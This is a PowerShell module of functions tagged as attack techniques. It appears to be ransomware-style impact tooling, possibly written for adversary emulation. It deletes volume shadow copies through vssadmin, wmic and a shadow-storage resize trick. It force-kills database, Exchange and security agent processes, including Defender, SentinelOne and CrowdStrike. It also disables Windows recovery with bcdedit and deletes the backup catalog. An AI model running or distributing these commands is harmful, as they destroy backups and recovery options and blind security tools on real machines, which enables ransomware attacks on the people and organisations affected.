function Invoke-ShadowCopyDeletion {
    Param([int]$Method = 1)
    
    Write-Host "[TTP] Executing LETHAL Shadow Copy Deletion (Method: $Method)..." -ForegroundColor Red
    
    switch ($Method) {
        1 {
            # Method 1: vssadmin (Standard Signature)
            Write-Host "[TTP] Calling vssadmin.exe delete shadows /all /quiet" -ForegroundColor Gray
            vssadmin.exe delete shadows /all /quiet 2>$null
        }
        2 {
            # Method 2: WMIC (Administrative Flow)
            Write-Host "[TTP] Calling wmic shadowcopy delete" -ForegroundColor Gray
            wmic shadowcopy delete /nointeractive 2>$null
        }
        3 {
            # Method 3: VSS Cota Limit Compression (Behavioral Bypass)
            Write-Host "[TTP] Resizing shadowstorage to 401MB (Force Purge)..." -ForegroundColor Gray
            vssadmin resize shadowstorage /for=C: /on=C: /maxsize=401MB 2>$null
            Write-Host "[TTP] VSS Storage Purge triggered via scarcity." -ForegroundColor Green
        }
    }
}

function Terminate-TargetServices {
    Write-Host "[TTP] Terminating critical systems and database services..." -ForegroundColor Red
    
    $Targets = @(
        "sqlservr", "sqlagent", "oracle", "msdtc", "exchange", 
        "WinDefend", "SentinelAgent", "CortexAgent", "CrowdStrike"
    )
    
    foreach ($svc in $Targets) {
        Write-Host "[TTP] Stopping/Killing: $svc" -ForegroundColor Gray
        # Try service stop first
        Stop-Service -Name $svc -ErrorAction SilentlyContinue
        # Force kill the process
        taskkill /F /IM "$svc.exe" /T 2>$null
    }
}

function Disable-Recovery {
    Write-Host "[TTP] Sabotaging Windows Recovery environment..." -ForegroundColor Red
    bcdedit /set {default} recoveryenabled no 2>$null
    bcdedit /set {default} bootstatuspolicy ignoreallfailures 2>$null
    wbadmin delete catalog -quiet 2>$null
}

Export-ModuleMember -Function Invoke-ShadowCopyDeletion, Terminate-TargetServices, Disable-Recovery
